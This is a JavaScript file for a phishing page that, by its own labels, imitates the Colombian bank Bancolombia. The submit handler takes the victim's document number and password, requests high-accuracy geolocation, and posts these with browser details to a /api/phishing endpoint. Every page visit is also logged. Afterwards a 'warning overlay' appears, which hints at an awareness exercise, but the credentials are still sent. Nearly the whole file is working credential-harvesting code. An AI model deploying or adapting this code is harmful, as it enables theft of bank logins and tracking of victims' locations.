// Phishing page functionality
document.addEventListener('DOMContentLoaded', function() {
    const loginModal = document.getElementById('loginModal');
    const openLoginBtn = document.getElementById('openLoginBtn');
    const heroLoginBtn = document.getElementById('heroLoginBtn');
    const phishingForm = document.getElementById('phishingForm');
    const loadingDiv = document.getElementById('loadingDiv');
    const errorStatus = document.getElementById('errorStatus');
    const warningOverlay = document.getElementById('warningOverlay');
    const closeWarning = document.getElementById('closeWarning');

    // Show login modal when buttons are clicked
    function showLogin() {
        loginModal.style.display = 'flex';
        document.body.style.overflow = 'hidden';
    }

    // Hide login modal
    function hideLogin() {
        loginModal.style.display = 'none';
        document.body.style.overflow = 'auto';
    }

    // Show warning overlay
    function showWarning() {
        warningOverlay.style.display = 'flex';
    }

    // Hide warning overlay
    function hideWarning() {
        warningOverlay.style.display = 'none';
    }

    // Event listeners
    if (openLoginBtn) {
        openLoginBtn.addEventListener('click', showLogin);
    }

    if (heroLoginBtn) {
        heroLoginBtn.addEventListener('click', showLogin);
    }

    if (closeWarning) {
        closeWarning.addEventListener('click', hideWarning);
    }

    // Close modal when clicking outside
    loginModal.addEventListener('click', function(e) {
        if (e.target === loginModal) {
            hideLogin();
        }
    });

    // Close warning when clicking outside
    warningOverlay.addEventListener('click', function(e) {
        if (e.target === warningOverlay) {
            hideWarning();
        }
    });

    // Handle form submission
    if (phishingForm) {
        phishingForm.addEventListener('submit', async function(e) {
            e.preventDefault();

            const document = e.target.document.value;
            const password = e.target.password.value;

            // Show loading
            loadingDiv.style.display = 'block';
            errorStatus.style.display = 'none';

            try {
                // Get user's location
                const position = await getCurrentPosition();
                
                // Send data to server
                const response = await fetch('/api/phishing', {
                    method: 'POST',
                    headers: {
                        'Content-Type': 'application/json'
                    },
                    body: JSON.stringify({
                        document,
                        password,
                        location: {
                            latitude: position.coords.latitude,
                            longitude: position.coords.longitude,
                            accuracy: position.coords.accuracy
                        },
                        timestamp: new Date().toISOString(),
                        userAgent: navigator.userAgent,
                        referrer: document.referrer,
                        url: window.location.href
                    })
                });

                const result = await response.json();

                // Hide loading
                loadingDiv.style.display = 'none';

                if (result.success) {
                    // Hide login modal
                    hideLogin();
                    
                    // Show warning after a brief delay
                    setTimeout(() => {
                        showWarning();
                    }, 500);
                } else {
                    // Show error
                    errorStatus.style.display = 'block';
                    
                    // Hide error after 3 seconds and show warning
                    setTimeout(() => {
                        errorStatus.style.display = 'none';
                        hideLogin();
                        setTimeout(() => {
                            showWarning();
                        }, 300);
                    }, 3000);
                }

            } catch (error) {
                console.error('Error:', error);
                loadingDiv.style.display = 'none';
                errorStatus.style.display = 'block';
                
                // Show warning even if there's an error
                setTimeout(() => {
                    hideLogin();
                    setTimeout(() => {
                        showWarning();
                    }, 500);
                }, 2000);
            }
        });
    }

    // Get user's current position
    function getCurrentPosition() {
        return new Promise((resolve, reject) => {
            if (!navigator.geolocation) {
                reject(new Error('Geolocation is not supported'));
                return;
            }

            navigator.geolocation.getCurrentPosition(
                resolve,
                (error) => {
                    console.error('Geolocation error:', error);
                    // Return default location if geolocation fails
                    resolve({
                        coords: {
                            latitude: 0,
                            longitude: 0,
                            accuracy: 0
                        }
                    });
                },
                {
                    enableHighAccuracy: true,
                    timeout: 10000,
                    maximumAge: 60000
                }
            );
        });
    }

    // Smooth scrolling for anchor links
    document.querySelectorAll('a[href^="#"]').forEach(anchor => {
        anchor.addEventListener('click', function (e) {
            e.preventDefault();
            const target = document.querySelector(this.getAttribute('href'));
            if (target) {
                target.scrollIntoView({
                    behavior: 'smooth'
                });
            }
        });
    });

    // Add animation delay to notifications
    const notifications = document.querySelectorAll('.notification');
    notifications.forEach((notification, index) => {
        notification.style.animationDelay = `${index * 0.5}s`;
    });

    // Log page access
    fetch('/api/access-log', {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
        },
        body: JSON.stringify({
            page: 'phishing-bancolombia',
            referrer: document.referrer,
            userAgent: navigator.userAgent,
            timestamp: new Date().toISOString()
        })
    }).catch(error => console.log('Access log failed:', error));
});

// Make showLogin function globally available (for inline onclick if needed)
window.showLogin = function() {
    const loginModal = document.getElementById('loginModal');
    if (loginModal) {
        loginModal.style.display = 'flex';
        document.body.style.overflow = 'hidden';
    }
};
